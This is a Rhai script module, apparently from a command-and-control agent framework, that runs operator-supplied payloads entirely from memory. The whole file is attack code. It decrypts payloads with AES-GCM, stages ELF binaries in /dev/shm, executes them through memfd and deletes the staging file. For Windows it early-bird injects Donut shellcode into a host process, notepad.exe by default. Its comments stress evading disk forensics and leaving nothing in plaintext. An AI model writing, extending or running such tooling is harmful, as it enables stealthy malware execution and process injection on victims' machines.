// mem_exec.rhai - run a payload entirely from memory (GodPotato-style bypass
// generalized to ANY exe), v2: zero panel round-trip for the payload.
// - kind=elf: b64 ELF -> python decrypts (opt) -> writes tokenized staging
// file under /dev/shm (tmpfs = never hits disk platters) ->
// internal_memfd_exec_file execs it from a memfd and BURNS the
// staging file. Nothing plaintext crosses the panel link back.
// - kind=exe: b64 DONUT shellcode -> early-bird inject (windows dep;
// requires injectionpack). Payload arg arrives one-way only.
// - kind=sc: raw b64 shellcode -> native_inject_spawn_early_bird.
// args: panel kind payload_b64 key_hex host_binary

let venv = "./data/ad_bridge";
let kind = args[1];
let payload = args[2];
let key = args[3];
let host = args[4];
if host == "" { host = "notepad.exe"; }
if kind == "" || payload == "" {
    return "ERROR usage: mem_exec panel elf|exe|sc payload_b64 key_hex [host_binary]";
}
let b64_key = internal_base64_encode(key);
let b64_payload = internal_base64_encode(payload);
let b64_host = internal_base64_encode(host);
let b64_kind = internal_base64_encode(kind);

if kind == "elf" {
    // stage to tmpfs, exec via memfd, burn staging - all agent-side
    let code = "import base64 as _b64\n";
    code = code + "def _b64d(s):\n    return _b64.b64decode(s).decode()\n";
    code = code + "import os, sys, uuid\n";
    code = code + "from cryptography.hazmat.primitives.ciphers.aead import AESGCM\n";
    code = code + "kind, payload, key, host = ";
    code = code + "_b64d(\"" + b64_kind + "\")" + ", " + "_b64d(\"" + b64_payload + "\")" + ", ";
    code = code + "_b64d(\"" + b64_key + "\")" + ", " + "_b64d(\"" + b64_host + "\")\n";
    code = code + "data = _b64.b64decode(payload)\n";
    code = code + "if key:\n";
    code = code + "    data = AESGCM(bytes.fromhex(key)).decrypt(data[:12], data[12:], None)\n";
    code = code + "if len(data) < 4 or data[:4] != b'\\x7fELF':\n";
    code = code + "    print('MEMEXEC_ERR not an ELF after decrypt'); sys.exit(0)\n";
    code = code + "tok = '/dev/shm/' + uuid.uuid4().hex\n";
    code = code + "open(tok, 'wb').write(data)\n";
    code = code + "print('STAGE ' + tok + ' ' + str(len(data)))\n";
    let r = internal_python_in_venv(venv, code);
    if !(r.starts_with("STAGE ")) { return "MEMEXEC_ERR staging: " + r; }
    let parts = r.split(" ");
    if parts.len() < 2 { return "MEMEXEC_ERR bad stage line: " + r; }
    let tok = parts[1];
    return internal_memfd_exec_file(tok, "[]");
}

// exe / sc: shellcode path (donut-packed PE), one-way arg delivery
let sc = payload;
if key != "" {
    let dcode = "import base64 as _b64\n";
    dcode = dcode + "def _b64d(s):\n    return _b64.b64decode(s).decode()\n";
    dcode = dcode + "from cryptography.hazmat.primitives.ciphers.aead import AESGCM\n";
    dcode = dcode + "k, p = _b64d(\"" + b64_key + "\"), _b64d(\"" + b64_payload + "\")\n";
    dcode = dcode + "raw = _b64.b64decode(p)\n";
    dcode = dcode + "print('SCB64 ' + _b64.b64encode(AESGCM(bytes.fromhex(k)).decrypt(raw[:12], raw[12:], None)).decode())\n";
    let dr = internal_python_in_venv(venv, dcode);
    if !(dr.starts_with("SCB64 ")) { return "MEMEXEC_ERR decrypt: " + dr; }
    let dparts = dr.split(" ");
    sc = dparts[1];
}
return native_inject_spawn_early_bird(host, sc);
